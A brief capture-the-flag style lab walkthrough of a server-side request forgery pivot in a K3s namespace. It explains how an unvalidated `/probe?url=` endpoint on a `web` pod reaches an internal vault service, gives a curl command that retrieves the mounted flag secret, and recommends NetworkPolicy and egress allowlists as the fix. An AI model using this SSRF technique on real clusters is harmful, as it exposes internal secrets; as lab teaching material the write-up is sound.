# K3s Namespace Cluster Pivot — Walkthrough

## Vulnerability Mechanics
- `web` and `internal-vault` run in an isolated K3s namespace (`eh-inst-<shortId>`).
- `eh-flag` Secret is mounted read-only (`/run/secrets/eh_flag`) **only** on `internal-vault`, never on `web` or in environment variables.
- Because `web` has an unvalidated `/probe?url=` endpoint and shares cluster DNS inside the namespace, an attacker can reach `http://internal-vault:9000/secret`.

## Exploitation
```bash
curl -H "Host: <instance>.labs.localhost" \
  "http://127.0.0.1:8080/probe?url=http://internal-vault:9000/secret"
```

## Remediation
Add a `NetworkPolicy` allowing `internal-vault` ingress only from authorized backend pods (not the public `web` Ingress pod) and enforce socket-level SSRF egress allowlists.
